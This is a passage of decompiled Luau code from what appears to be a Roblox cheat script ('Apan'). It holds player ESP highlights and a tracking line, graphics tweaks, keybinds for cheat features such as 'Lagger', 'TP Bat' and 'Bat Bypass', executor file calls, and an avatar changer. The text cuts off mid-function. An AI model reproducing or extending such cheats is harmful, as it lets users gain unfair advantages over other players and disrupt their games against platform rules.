            return
        end
        v76 = true
        for w4, w5 in ipairs(v1:GetPlayers()) do
            v82(w5)
        end
        local w1 = 0
        v78 = v72.Heartbeat:Connect(function(c1) -- [fn_2_243_1]
            w1 = w1 + (c1 or 0)
            if w1 < 0.15 then
                return
            end
            w1 = 0
            for x5, x6 in pairs(v77) do
                pcall(v83, x5, x6)
            end
        end)
        v79 = v1.PlayerAdded:Connect(function(c1) -- [fn_2_243_2]
            if not v76 then
                return
            end
            task.wait(0.3)
            v82(c1)
        end)
        v80 = v1.PlayerRemoving:Connect(v81)
    end
    local v86 = false
    local v87, v88, v89 = nil, nil, nil
    local v90, v91 = nil, math.huge
    v4.onEspTheme = function() -- [fn_2_244]
        v74 = v4.THEMES[v4.themeName].ESP
        for w4, w5 in pairs(v77) do
            pcall(function() -- [fn_2_244_1]
                w5.highlight.FillColor = v74
                local x1 = w5.tag:FindFirstChildOfClass("TextLabel")
                if x1 then
                    x1.TextColor3 = v74
                end
            end)
        end
        if v88 then
            pcall(function() -- [fn_2_244_2]
                v88.BackgroundColor3 = v74
            end)
        end
    end
    local v92 = function() -- [fn_2_245]
        v86 = false
        if v89 then
            v89:Disconnect()
            v89 = nil
        end
        if v87 then
            pcall(function() -- [fn_2_245_1]
                v87:Destroy()
            end)
        end
        local w1, w2, w3, w4 = nil, nil, nil, math.huge
        v87 = w1
        v88 = w2
        v90 = w3
        v91 = w4
    end
    local v93 = function() -- [fn_2_246]
        v92()
        v86 = true
        v87 = Instance.new("ScreenGui")
        v87.Name = "ApanESPLine"
        v87.IgnoreGuiInset = true
        v87.ResetOnSpawn = false
        v87.DisplayOrder = 1000
        v87.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        v87.Parent = v75()
        v88 = Instance.new("Frame")
        v88.AnchorPoint = Vector2.new(0.5, 0.5)
        v88.BorderSizePixel = 0
        v88.Visible = false
        v88.BackgroundColor3 = v74
        v88.Parent = v87
        local w1 = Instance.new("UIStroke", v88)
        w1.Color = Color3.new(1, 1, 1)
        w1.Thickness = 0.7
        w1.Transparency = 0.45
        v89 = v72.RenderStepped:Connect(function(c1) -- [fn_2_246_1]
            if (not v86) or (not v88) then
                return
            end
            local x2 = pcall(function() -- [fn_2_246_1_1]
                local y1 = workspace.CurrentCamera
                local y2 = v73.Character
                local y3 = y2 and ((y2:FindFirstChild("LowerTorso") or y2:FindFirstChild("HumanoidRootPart")) or y2:FindFirstChild("Torso"))
                if (not y1) or (not y3) then
                    v88.Visible = false
                    return
                end
                local y4 = y3.Position
                v91 = v91 + (c1 or 0)
                local y5 = v90 and v90.Parent
                if y5 then
                    local y6 = v90.Parent:FindFirstChildOfClass("Humanoid")
                    y5 = (not y6) or (y6.Health > 0)
                end
                if (v91 >= 0.12) or (not y5) then
                    v91 = 0
                    local y6, y7 = nil, math.huge
                    for y11, y12 in ipairs(v1:GetPlayers()) do
                        if not ((y12 ~= v73) and y12.Character) then
                            continue
                        end
                        local y13 = y12.Character:FindFirstChildOfClass("Humanoid")
                        local y14 = y12.Character:FindFirstChild("HumanoidRootPart") or y12.Character:FindFirstChild("Torso")
                        if (y14 and y14:IsA("BasePart")) and ((not y13) or (y13.Health > 0)) then
                            local y15 = y14.Position - y4
                            local y16 = y15:Dot(y15)
                            if y16 < y7 then
                                local y17, y18 = y14, y16
                                y6 = y17
                                y7 = y18
                            end
                        end
                    end
                    v90 = y6
                end
                if (not v90) or (not v90.Parent) then
                    v88.Visible = false
                    return
                end
                local y6 = y1:WorldToViewportPoint(y4 - Vector3.new(0, y3.Size.Y * 0.35, 0))
                local y7, y8 = y1:WorldToViewportPoint(v90.Position)
                local y9 = y1.ViewportSize
                local y10 = Vector2.new(y6.X, y6.Y)
                local y11 = Vector2.new(y7.X, y7.Y)
                if (not y8) or (y7.Z <= 0) then
                    local y12 = y9 * 0.5
                    local y13 = y11 - y12
                    if y7.Z <= 0 then
                        y13 = -y13
                    end
                    if y13.Magnitude < 0.001 then
                        y13 = Vector2.new(0, -1)
                    end
                    local y14 = Vector2.new(math.max(8, y12.X - 8), math.max(8, y12.Y - 8))
                    local y15 = y14.X / math.max(math.abs(y13.X), 0.001)
                    local y16 = y14.Y / math.max(math.abs(y13.Y), 0.001)
                    y11 = y12 + (y13 * math.min(y15, y16))
                end
                if ((((y6.Z <= 0) or (y10.X < 0)) or (y10.X > y9.X)) or (y10.Y < 0)) or (y10.Y > y9.Y) then
                    y10 = Vector2.new(y9.X * 0.5, y9.Y - 8)
                end
                local y12 = y11 - y10
                local y13 = (y10 + y11) * 0.5
                v88.Position = UDim2.fromOffset(y13.X, y13.Y)
                v88.Size = UDim2.fromOffset(math.max(y12.Magnitude, 1), 2)
                v88.Rotation = math.deg(math.atan2(y12.Y, y12.X))
                v88.Visible = true
            end)
            if (not x2) and v88 then
                v88.Visible = false
            end
        end)
    end
    local v94 = Instance.new("UIScale", v22)
    v94.Scale = 1
    local v95 = function(b1, b2, b3, b4, b5) -- [fn_2_247]
        local w6 = Instance.new("TextBox")
        w6.Name = b2
        w6.Size = UDim2.new(0, 40, 0, 22)
        w6.Position = UDim2.new(1, -48, 0, b3 - 2)
        w6.BackgroundColor3 = v5
        w6.Text = tostring(b4)
        w6.Font = Enum.Font.GothamBold
        w6.TextSize = 12
        w6.TextColor3 = v10
        w6.TextXAlignment = Enum.TextXAlignment.Center
        w6.ClearTextOnFocus = false
        w6.Parent = b1
        local w7 = Instance.new("UICorner", w6)
        w7.CornerRadius = UDim.new(0, 6)
        local w8 = Instance.new("UIStroke", w6)
        w8.Color = v8
        w8.Thickness = 1.5
        w6:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_247_1]
            local x1 = w6.Text:gsub("%D", "")
            if w6.Text ~= x1 then
                w6.Text = x1
            end
        end)
        local w9 = b4
        local w10 = function() -- [fn_2_247_2]
            local x1 = tonumber(w6.Text)
            if x1 then
                w9 = b5(x1)
                w6.Text = tostring(w9)
            else
                w6.Text = tostring(w9)
            end
        end
        w6.FocusLost:Connect(w10)
        v47.apply[b2] = w10
        return w6
    end
    local v96 = function(b1, b2, b3, b4) -- [fn_2_248]
        local w5 = Instance.new("Frame")
        w5.Name = b1
        w5.Size = UDim2.new(1, 0, 0, b3)
        w5.BackgroundColor3 = v6
        w5.BorderSizePixel = 0
        w5.LayoutOrder = b4
        w5.Parent = v45
        local w6 = Instance.new("UICorner", w5)
        w6.CornerRadius = UDim.new(0, 10)
        local w7 = Instance.new("UIStroke", w5)
        w7.Color = v8
        w7.Thickness = 1.5
        local w8 = Instance.new("TextLabel")
        w8.BackgroundTransparency = 1
        w8.Position = UDim2.new(0, 8, 0, 4)
        w8.Size = UDim2.new(0, 100, 0, 16)
        w8.Text = b2
        w8.Font = Enum.Font.GothamBold
        w8.TextSize = 11
        w8.TextColor3 = v12
        w8.TextXAlignment = Enum.TextXAlignment.Left
        w8.Parent = w5
        return w5
    end
    local v97 = v96("EspPanel", "ESP", 92, 2)
    v52(v97, UDim2.new(0, 8, 0, 26), "Player ESP", UDim2.new(0, 100, 0, 18))
    v51(v97, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_249]
        if b1 then
            v85()
        else
            v84()
        end
    end)
    v52(v97, UDim2.new(0, 8, 0, 58), "ESP Line", UDim2.new(0, 100, 0, 18))
    v51(v97, UDim2.new(1, -44, 0, 58), false, function(b1) -- [fn_2_250]
        if b1 then
            v93()
        else
            v92()
        end
    end)
    local v98 = v96("DisplayPanel", "DISPLAY", 92, 3)
    v52(v98, UDim2.new(0, 8, 0, 26), "UI Scale", UDim2.new(0, 90, 0, 18))
    v95(v98, "UIScaleBox", 26, 100, function(b1) -- [fn_2_251]
        b1 = math.clamp(b1, 50, 150)
        v94.Scale = b1 / 100
        return b1
    end)
    v52(v98, UDim2.new(0, 8, 0, 58), "Button Scale", UDim2.new(0, 90, 0, 18))
    v95(v98, "ButtonScaleBox", 58, 100, function(b1) -- [fn_2_252]
        b1 = math.clamp(b1, 50, 200)
        if v47.applyButtonScale then
            v47.applyButtonScale(b1 / 100)
        end
        return b1
    end)
    v45 = v44.MAIN
    v45 = v44.CONFIG
    local v72 = game:GetService("RunService")
    local v73 = game:GetService("Lighting")
    local v74 = game:GetService("Workspace")
    local v75 = false
    local v76 = setmetatable({}, {__mode = "k"})
    local v77 = nil
    local v78 = {}
    local v79 = {ParticleEmitter = true, Trail = true, Beam = true, Smoke = true, Fire = true, Sparkles = true, BlurEffect = true, BloomEffect = true, DepthOfFieldEffect = true, SunRaysEffect = true}
    local v80 = function(b1) -- [fn_2_253]
        if v79[b1.ClassName] and (not string.find(b1.Name, "^Apan")) then
            if v76[b1] == nil then
                v76[b1] = b1.Enabled
            end
            b1.Enabled = false
        end
    end
    local v81 = function(b1) -- [fn_2_254]
        v75 = b1
        if b1 then
            v77 = {shadows = v73.GlobalShadows, quality = nil}
            pcall(function() -- [fn_2_254_1]
                v77.quality = settings().Rendering.QualityLevel
            end)
            v73.GlobalShadows = false
            pcall(function() -- [fn_2_254_2]
                settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
            end)
            for w5, w6 in ipairs(v74:GetDescendants()) do
                v80(w6)
            end
            for w5, w6 in ipairs(v73:GetDescendants()) do
                v80(w6)
            end
            table.insert(v78, v74.DescendantAdded:Connect(v80))
            table.insert(v78, v73.DescendantAdded:Connect(v80))
        else
            for w5, w6 in ipairs(v78) do
                w6:Disconnect()
            end
            v78 = {}
            for w5, w6 in pairs(v76) do
                if w5 and w5.Parent then
                    pcall(function() -- [fn_2_254_3]
                        w5.Enabled = w6
                    end)
                end
                v76[w5] = nil
            end
            if v77 then
                v73.GlobalShadows = v77.shadows
                if v77.quality then
                    pcall(function() -- [fn_2_254_4]
                        settings().Rendering.QualityLevel = v77.quality
                    end)
                end
                v77 = nil
            end
        end
    end
    local v82 = false
    local v83 = nil
    local v84 = function() -- [fn_2_255]
        local w1 = (v83 and tonumber(v83.Text)) or 65
        if not w1 then
            w1 = 65
        end
        return math.clamp(w1, 30, 100) / 100
    end
    local v85 = function(b1) -- [fn_2_256]
        v82 = b1
        pcall(function() -- [fn_2_256_1]
            v72:UnbindFromRenderStep("ApanStretchRes")
        end)
        if b1 then
            v72:BindToRenderStep("ApanStretchRes", Enum.RenderPriority.Camera.Value + 1, function() -- [fn_2_256_2]
                local x1 = v74.CurrentCamera
                if x1 then
                    x1.CFrame = x1.CFrame * CFrame.new(0, 0, 0, 1, 0, 0, 0, v84(), 0, 0, 0, 1)
                end
            end)
        end
    end
    local v86 = {}
    local v87 = function(b1) -- [fn_2_257]
        for w5, w6 in ipairs(v86) do
            if not (w6) then
                continue
            end
            w6:Destroy()
        end
        v86 = {}
        if b1 then
            local w2 = Instance.new("ColorCorrectionEffect")
            w2.Name = "ApanVividCC"
            w2.Saturation = 0.35
            w2.Contrast = 0.15
            w2.Brightness = 0.02
            w2.Parent = v73
            local w3 = Instance.new("BloomEffect")
            w3.Name = "ApanVividBloom"
            w3.Intensity = 0.35
            w3.Size = 24
            w3.Threshold = 1.6
            w3.Parent = v73
            local w4 = Instance.new("SunRaysEffect")
            w4.Name = "ApanVividSun"
            w4.Intensity = 0.08
            w4.Spread = 0.6
            w4.Parent = v73
            v86 = {w2, w3, w4}
        end
    end
    local v88 = Instance.new("Frame")
    v88.Name = "GraphicsPanel"
    v88.Size = UDim2.new(1, 0, 0, 150)
    v88.BackgroundColor3 = v6
    v88.BorderSizePixel = 0
    v88.LayoutOrder = 3
    v88.Parent = v45
    local v89 = Instance.new("UICorner", v88)
    v89.CornerRadius = UDim.new(0, 10)
    local v90 = Instance.new("UIStroke", v88)
    v90.Color = v8
    v90.Thickness = 1.5
    local v91 = Instance.new("TextLabel")
    v91.BackgroundTransparency = 1
    v91.Position = UDim2.new(0, 8, 0, 4)
    v91.Size = UDim2.new(0, 100, 0, 16)
    v91.Text = "GRAPHICS"
    v91.Font = Enum.Font.GothamBold
    v91.TextSize = 11
    v91.TextColor3 = v12
    v91.TextXAlignment = Enum.TextXAlignment.Left
    v91.Parent = v88
    v52(v88, UDim2.new(0, 8, 0, 26), "Anti Lag", UDim2.new(0, 100, 0, 18))
    local v92, v93 = v51(v88, UDim2.new(1, -44, 0, 26), false, v81)
    v52(v88, UDim2.new(0, 8, 0, 58), "Stretch Res", UDim2.new(0, 100, 0, 18))
    local v94, v95 = v51(v88, UDim2.new(1, -44, 0, 58), false, v85)
    v52(v88, UDim2.new(0, 8, 0, 90), "Stretch %", UDim2.new(0, 100, 0, 18))
    v83 = Instance.new("TextBox")
    v83.Name = "StretchValue"
    v83.Size = UDim2.new(0, 36, 0, 22)
    v83.Position = UDim2.new(1, -44, 0, 88)
    v83.BackgroundColor3 = v5
    v83.Text = "65"
    v83.Font = Enum.Font.GothamBold
    v83.TextSize = 12
    v83.TextColor3 = v10
    v83.TextXAlignment = Enum.TextXAlignment.Center
    v83.ClearTextOnFocus = false
    v83.Parent = v88
    local v96 = Instance.new("UICorner", v83)
    v96.CornerRadius = UDim.new(0, 6)
    local v97 = Instance.new("UIStroke", v83)
    v97.Color = v7
    v97.Thickness = 1
    v83:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_258]
        local w1 = v83.Text:gsub("%D", "")
        if v83.Text ~= w1 then
            v83.Text = w1
        end
    end)
    v83.FocusLost:Connect(function() -- [fn_2_259]
        local w1 = tonumber(v83.Text)
        if not w1 then
            v83.Text = "65"
            return
        end
        v83.Text = tostring(math.clamp(w1, 30, 100))
    end)
    v52(v88, UDim2.new(0, 8, 0, 122), "Vivid Graphics", UDim2.new(0, 100, 0, 18))
    local v98, v99 = v51(v88, UDim2.new(1, -44, 0, 122), false, v87)
    v46.AntiLag = {get = function() -- [fn_2_260]
        return v75
    end, set = function(b1) -- [fn_2_261]
        v93(b1)
        v81(b1)
    end}
    v46.StretchRes = {get = function() -- [fn_2_262]
        return v82
    end, set = function(b1) -- [fn_2_263]
        v95(b1)
        v85(b1)
    end}
    v46.VividGraphics = {get = function() -- [fn_2_264]
        return (#v86) > 0
    end, set = function(b1) -- [fn_2_265]
        v99(b1)
        v87(b1)
    end}
    v45 = v44.MAIN
    v45 = v44.KEYBINDS
    local v72 = game:GetService("HttpService")
    local v73 = "ApanKeybinds_" .. (tostring(v3.UserId) .. ".json")
    v46.HideGUI = {get = function() -- [fn_2_266]
        return not v22.Visible
    end, set = function(b1) -- [fn_2_267]
        v22.Visible = not b1
    end}
    local v74 = {{"DropBR", "Drop Brainrot"}, {"TpDown", "TP Down"}, {"AutoTpDown", "Auto TP Down"}, {"HideGUI", "Hide GUI"}, {"Carry", "Carry Mode"}, {"Lagger1", "Lagger Normal"}, {"Lagger2", "Lagger Carry"}, {"AutoLeft", "Auto Left"}, {"AutoRight", "Auto Right"}, {"BatV2", "TP Bat"}, {"InstaReset", "Insta Reset"}, {"BatBypass", "Bat Bypass"}}
    local v75 = {}
    local v76 = {}
    local v77 = nil
    local v78 = function() -- [fn_2_268]
        return ((type(writefile) == "function") and (type(readfile) == "function")) and (type(isfile) == "function")
    end
    local v79 = function() -- [fn_2_269]
        if not v78() then
            return
        end
        local w1 = {}
        for w5, w6 in pairs(v75) do
            w1[w5] = w6.Name
        end
        pcall(function() -- [fn_2_269_1]
            writefile(v73, v72:JSONEncode(w1))
        end)
    end
    local v80 = function(b1) -- [fn_2_270]
        local w2 = v76[b1]
        if not w2 then
            return
        end
        if v77 == b1 then
            w2.Text = "..."
            w2.TextColor3 = v12
        else
            local w3 = v75[b1]
            w2.Text = (w3 and w3.Name) or "None"
            w2.TextColor3 = (w3 and v10) or v11
        end
    end
    local v81 = function(b1, b2) -- [fn_2_271]
        if b2 then
            for w6, w7 in pairs(v75) do
                if not ((w7 == b2) and (w6 ~= b1)) then
                    continue
                end
                v75[w6] = nil
                v80(w6)
            end
            v75[b1] = b2
        else
            v75[b1] = nil
        end
        v80(b1)
        v79()
    end
    local v82 = Instance.new("Frame")
    v82.Name = "KeybindsPanel"
    v82.Size = UDim2.new(1, 0, 0, 30 + ((#v74) * 28))
    v82.BackgroundColor3 = v6
    v82.BorderSizePixel = 0
    v82.LayoutOrder = 1
    v82.Parent = v45
    local v83 = Instance.new("UICorner", v82)
    v83.CornerRadius = UDim.new(0, 10)
    local v84 = Instance.new("UIStroke", v82)
    v84.Color = v8
    v84.Thickness = 1.5
    local v85 = Instance.new("TextLabel")
    v85.BackgroundTransparency = 1
    v85.Position = UDim2.new(0, 8, 0, 4)
    v85.Size = UDim2.new(1, -16, 0, 16)
    v85.Text = "KEYBINDS  (Esc/Backspace = clear)"
    v85.Font = Enum.Font.GothamBold
    v85.TextSize = 10
    v85.TextColor3 = v12
    v85.TextXAlignment = Enum.TextXAlignment.Left
    v85.Parent = v82
    for v89, v90 in ipairs(v74) do
        local v91, v92 = v90[1], v90[2]
        local v93 = 24 + ((v89 - 1) * 28)
        v52(v82, UDim2.new(0, 8, 0, v93 + 2), v92, UDim2.new(0, 84, 0, 18))
        local v94 = Instance.new("TextButton")
        v94.Name = "Bind_" .. v91
        v94.Size = UDim2.new(0, 52, 0, 22)
        v94.Position = UDim2.new(1, -60, 0, v93)
        v94.BackgroundColor3 = v5
        v94.AutoButtonColor = false
        v94.Font = Enum.Font.GothamBold
        v94.TextSize = 10
        v94.TextColor3 = v11
        v94.Text = "None"
        v94.TextTruncate = Enum.TextTruncate.AtEnd
        v94.Parent = v82
        local v95 = Instance.new("UICorner", v94)
        v95.CornerRadius = UDim.new(0, 6)
        local v96 = Instance.new("UIStroke", v94)
        v96.Color = v7
        v96.Thickness = 1
        v76[v91] = v94
        v94.MouseButton1Click:Connect(function() -- [fn_2_272]
            local w1 = v77
            v77 = ((v77 == v91) and nil) or v91
            if w1 then
                v80(w1)
            end
            v80(v91)
        end)
    end
    v2.InputBegan:Connect(function(b1, b2) -- [fn_2_273]
        if b1.UserInputType ~= Enum.UserInputType.Keyboard then
            return
        end
        if v77 then
            local w3 = v77
            v77 = nil
            if (b1.KeyCode == Enum.KeyCode.Escape) or (b1.KeyCode == Enum.KeyCode.Backspace) then
                v81(w3, nil)
            else
                v81(w3, b1.KeyCode)
            end
            v80(w3)
            return
        end
        if b2 then
            return
        end
        for w6, w7 in pairs(v75) do
            if not (w7 == b1.KeyCode) then
                continue
            end
            local w8 = v46[w6]
            if w8 then
                local w9, w10 = pcall(function() -- [fn_2_273_1]
                    if w6 == "TpDown" then
                        w8.set(true)
                    else
                        w8.set(not w8.get())
                    end
                end)
                if not w9 then
                    warn("[Apan Keybind] " .. (w6 .. (": " .. tostring(w10))))
                end
            end
        end
    end)
    local v86 = false
    if v78() then
        pcall(function() -- [fn_2_274]
            if isfile(v73) then
                local w1 = v72:JSONDecode(readfile(v73))
                for w5, w6 in pairs(w1) do
                    local w7, w8 = pcall(function() -- [fn_2_274_1]
                        return Enum.KeyCode[w6]
                    end)
                    if not ((w7 and w8) and v76[w5]) then
                        continue
                    end
                    v75[w5] = w8
                end
                v86 = true
            end
        end)
    end
    if not v86 then
        v75.HideGUI = Enum.KeyCode.RightShift
        v75.InstaReset = Enum.KeyCode.R
    end
    for v90 in pairs(v76) do
        v80(v90)
    end
    v45 = v44.MAIN
    v45 = v44.CONFIG
    local v72 = (function() -- [fn_2_275]
        local w1 = game:GetService("Players")
        local w2 = game:GetService("InsertService")
        local w3 = game:GetService("MarketplaceService")
        local w4 = game:GetService("HttpService")
        local w5 = w1.LocalPlayer
        local w6 = {{id = 10997283529, label = "ALIEN", hideOriginal = false, hideOriginalHead = true, clearOriginalWearables = true, bodyItems = {115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322}, items = {10997283529, 125085889448130}}, {label = "OUTFIT", hideOriginal = false, clearOriginalWearables = true, bodyItems = {115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322}, items = {125157548394108, 123231522991173, 74827642361405}}, {label = "OUTFIT 2", hideOriginal = false, clearOriginalWearables = true, bodyItems = {115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322}, scales = {HeightScale = 1, WidthScale = 0.85, DepthScale = 0.88, HeadScale = 0.95, BodyTypeScale = 1, ProportionScale = 0.85}, face = 86109936998865, faceMode = "decal", items = {136644276218918, 132022106987543, 131740907052260}}, {label = "OUTFIT 3", hideOriginal = false, headless = true, clearOriginalWearables = true, bodyItems = {115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322}, scales = {HeightScale = 1, WidthScale = 0.82, DepthScale = 0.85, HeadScale = 0.95, BodyTypeScale = 1, ProportionScale = 0.9}, layeredPuffiness = 0, items = {119331031817124, 84952305140948}}, {label = "OUTFIT 4", hideOriginal = false, headless = true, clearOriginalWearables = true, bodyItems = {115566893133129, 103980259507115, 109790632200416, 112532740065682, 120301257476322}, scales = {HeightScale = 1, WidthScale = 0.82, DepthScale = 0.85, HeadScale = 0.95, BodyTypeScale = 1, ProportionScale = 0.9}, layeredPuffiness = 0, items = {18902416696, 17739456422, 116750288839357, 12842417046, 122223069519702}}, {label = "OUTFIT 5", hideOriginal = false, clearOriginalWearables = true, items = {13935333090, 16110951997, 10632503818}}, {label = "OUTFIT 6", hideOriginal = false, headless = true, clearOriginalWearables = true, items = {74891470, 4390891467, 91274263831244, 128424248603010, 91151766440767, 17044638424}}, {label = "NEW SKIN", localOnly = true, preserveRig = true, hideOriginal = false, hideLeftLeg = true, hideRightLeg = true, clearOriginalWearables = true, items = {70414871864071, 14863917259, 133498027006138, 82277826177074}, accessorySlots = {[70414871864071] = Enum.AccessoryType.Waist, [14863917259] = Enum.AccessoryType.Neck, [133498027006138] = Enum.AccessoryType.Shoulder, [82277826177074] = Enum.AccessoryType.Sweater}}}
        local w7 = {Head = true, UpperTorso = true, LowerTorso = true, Torso = true, LeftUpperArm = true, LeftLowerArm = true, LeftHand = true, RightUpperArm = true, RightLowerArm = true, RightHand = true, LeftUpperLeg = true, LeftLowerLeg = true, LeftFoot = true, RightUpperLeg = true, RightLowerLeg = true, RightFoot = true, ["Left Arm"] = true, ["Right Arm"] = true, ["Left Leg"] = true, ["Right Leg"] = true}
        local w8 = {["Korblox-Deathspeaker-Right-Leg"] = "RightUpperLeg"}
        local w9 = {enabled = false, selected = 1, visuals = {}, hidden = {}, wearableConn = nil, headlessConn = nil, headlessLoop = nil, statsLoop = nil, savedWalkSpeed = nil, savedJumpPower = nil, originalDescription = nil, descriptionCharacter = nil, connections = {}}
        local w10 = function() -- [fn_2_275_1]
            local x1 = w5.Character or w5.CharacterAdded:Wait()
            local x2 = x1:FindFirstChildOfClass("Humanoid") or x1:WaitForChild("Humanoid", 8)
            local x3 = x1:FindFirstChild("HumanoidRootPart") or x1:WaitForChild("HumanoidRootPart", 8)
            return x1, x2, x3
        end
        local w11 = function() -- [fn_2_275_2]
            for x4, x5 in pairs(w9.hidden) do
                if not (x4 and x4.Parent) then
                    continue
                end
                pcall(function() -- [fn_2_275_2_1]
                    if (type(x5) == "table") and x5.basePart then
                        x4.LocalTransparencyModifier = x5.localTransparency
                        x4.Transparency = x5.transparency
                    elseif (type(x5) == "table") and x5.properties then
                        for y4, y5 in pairs(x5.properties) do
                            x4[y4] = y5
                        end
                    elseif (type(x5) == "table") and x5.property then
                        x4[x5.property] = x5.value
                    elseif x4:IsA("BasePart") then
                        x4.LocalTransparencyModifier = x5
                    elseif x4:IsA("Decal") or x4:IsA("Texture") then
                        x4.Transparency = x5
                    end
                end)
            end
            w9.hidden = {}
        end
        local w12 = nil
        local w13 = nil
        local w14 = nil
        local w15 = function() -- [fn_2_275_3]
            w12()
            if w9.wearableConn then
                w9.wearableConn:Disconnect()
                w9.wearableConn = nil
            end
            for x4, x5 in ipairs(w9.visuals) do
                if not (x5 and x5.Parent) then
                    continue
                end
                pcall(function() -- [fn_2_275_3_1]
                    x5:Destroy()
                end)
            end
            w9.visuals = {}
            w11()
        end
        local w16 = function(c1) -- [fn_2_275_4]
            for x5, x6 in ipairs(w9.visuals) do
                if not ((c1 == x6) or c1:IsDescendantOf(x6)) then
                    continue
                end
                return true
            end
            return false
        end
        local w17 = function(c1) -- [fn_2_275_5]
            w11()
            for x5, x6 in ipairs(c1:GetDescendants()) do
                if not (not w16(x6)) then
                    continue
                end
                if x6:IsA("BasePart") then
                    w9.hidden[x6] = x6.LocalTransparencyModifier
                    x6.LocalTransparencyModifier = 1
                elseif x6:IsA("Decal") or x6:IsA("Texture") then
                    w9.hidden[x6] = x6.Transparency
                    x6.Transparency = 1
                end
            end
        end
        local w18 = function(c1) -- [fn_2_275_6]
            local x2 = c1:FindFirstChild("Head")
            if (not x2) or (not x2:IsA("BasePart")) then
                return
            end
            if w9.hidden[x2] == nil then
                w9.hidden[x2] = {basePart = true, localTransparency = x2.LocalTransparencyModifier, transparency = x2.Transparency}
            elseif type(w9.hidden[x2]) ~= "table" then
                w9.hidden[x2] = {basePart = true, localTransparency = w9.hidden[x2], transparency = x2.Transparency}
            end
            x2.LocalTransparencyModifier = 1
            x2.Transparency = 1
            for x6, x7 in ipairs(x2:GetDescendants()) do
                if not ((x7:IsA("Decal") or x7:IsA("Texture")) and (w9.hidden[x7] == nil)) then
                    continue
                end
                w9.hidden[x7] = x7.Transparency
                x7.Transparency = 1
            end
        end
        local w19 = function(c1, c2) -- [fn_2_275_7]
            local x3 = {c2 .. "UpperLeg", c2 .. "LowerLeg", c2 .. "Foot", c2 .. " Leg", c2 .. "Toe"}
            for x7, x8 in ipairs(x3) do
                local x9 = c1:FindFirstChild(x8)
                if not (x9 and x9:IsA("BasePart")) then
                    continue
                end
                if w9.hidden[x9] == nil then
                    w9.hidden[x9] = {basePart = true, localTransparency = x9.LocalTransparencyModifier, transparency = x9.Transparency}
                elseif type(w9.hidden[x9]) ~= "table" then
                    w9.hidden[x9] = {basePart = true, localTransparency = w9.hidden[x9], transparency = x9.Transparency}
                end
                x9.LocalTransparencyModifier = 1
                x9.Transparency = 1
            end
        end
        local w20 = function(c1) -- [fn_2_275_8]
            w19(c1, "Left")
        end
        local w21 = function(c1) -- [fn_2_275_9]
            w19(c1, "Right")
        end
        w12 = function() -- [fn_2_275_10]
            if w9.headlessConn then
                pcall(w9.headlessConn.Disconnect, w9.headlessConn)
                w9.headlessConn = nil
            end
            if w9.headlessLoop then
                pcall(task.cancel, w9.headlessLoop)
                w9.headlessLoop = nil
            end
            if w9.statsLoop then
                pcall(task.cancel, w9.statsLoop)
                w9.statsLoop = nil
            end
        end
        w13 = function(c1, c2) -- [fn_2_275_11]
            w12()
            if ((not c2) or (not c1)) or (not ((c2.headless or c2.hideLeftLeg) or c2.hideRightLeg)) then
                return
            end
            if c2.headless then
                w18(c1)
            end
            if c2.hideLeftLeg then
                w20(c1)
            end
            if c2.hideRightLeg then
                w21(c1)
            end
            w9.headlessConn = c1.ChildAdded:Connect(function(d1) -- [fn_2_275_11_1]
                if d1:IsA("BasePart") and (c2.hideLeftLeg or c2.hideRightLeg) then
                    task.defer(function() -- [fn_2_275_11_1_1]
                        if w9.enabled and (w5.Character == c1) then
                            local z1 = w6[w9.selected]
                            if z1.hideLeftLeg then
                                w20(c1)
                            end
                            if z1.hideRightLeg then
                                w21(c1)
                            end
                        end
                    end)
                end
                if ((d1.Name == "Head") and d1:IsA("BasePart")) and w6[w9.selected].headless then
                    task.defer(function() -- [fn_2_275_11_1_2]
                        if (w9.enabled and (w5.Character == c1)) and w6[w9.selected].headless then
                            pcall(w18, c1)
                        end
                    end)
                end
            end)
            w9.headlessLoop = task.spawn(function() -- [fn_2_275_11_2]
                while w9.enabled and (w5.Character == c1) do
                    local y1 = w6[w9.selected]
                    if y1 and y1.headless then
                        local y2 = c1:FindFirstChild("Head")
                        if (y2 and y2:IsA("BasePart")) and (y2.LocalTransparencyModifier < 1) then
                            pcall(w18, c1)
                        end
                    end
                    if y1 and y1.hideLeftLeg then
                        pcall(w20, c1)
                    end
                    if y1 and y1.hideRightLeg then
                        pcall(w21, c1)
                    end
                    task.wait(0.6)
                end
            end)
        end
        w14 = function(c1) -- [fn_2_275_12]
            if w9.statsLoop then
                pcall(task.cancel, w9.statsLoop)
                w9.statsLoop = nil
            end
            w9.statsLoop = task.spawn(function() -- [fn_2_275_12_1]
                while w9.enabled and (w5.Character == c1) do
                    local y1 = c1:FindFirstChildOfClass("Humanoid")
                    if y1 then
                        if (w9.savedWalkSpeed ~= nil) and (y1.WalkSpeed ~= w9.savedWalkSpeed) then
                            y1.WalkSpeed = w9.savedWalkSpeed
                        end
                        if (w9.savedJumpPower ~= nil) and (y1.JumpPower ~= w9.savedJumpPower) then
                            y1.JumpPower = w9.savedJumpPower
                        end
                    end
                    task.wait(0.4)
                end
            end)
        end
        local w22 = {}
        w22 = function(c1, c2) -- [fn_2_275_13]
            for x6, x7 in ipairs(c1:GetChildren()) do
                if not ((x7:IsA("Shirt") or x7:IsA("Pants")) or x7:IsA("ShirtGraphic")) then
                    continue
                end
                if (not x7:GetAttribute("VX7LocalOnly")) and (w9.hidden[x7] == nil) then
                    local x8 = ((x7:IsA("Shirt") and "ShirtTemplate") or (x7:IsA("Pants") and "PantsTemplate")) or "Graphic"
                    w9.hidden[x7] = {property = x8, value = x7[x8]}
                    x7[x8] = ""
                end
            end
            for x6, x7 in ipairs(c1:GetDescendants()) do
                if not ((x7:IsA("Accessory") or x7:IsA("Accoutrement")) and (not x7:GetAttribute("VX7LocalOnly"))) then
                    continue
                end
                local x8 = x7:GetDescendants()
                if x7:IsA("BasePart") then
                    table.insert(x8, x7)
                end
                for x12, x13 in ipairs(x8) do
                    if x13:IsA("BasePart") then
                        local x14 = w9.hidden[x13]
                        if x14 == nil then
                            w9.hidden[x13] = {basePart = true, localTransparency = x13.LocalTransparencyModifier, transparency = x13.Transparency}
                        elseif type(x14) ~= "table" then
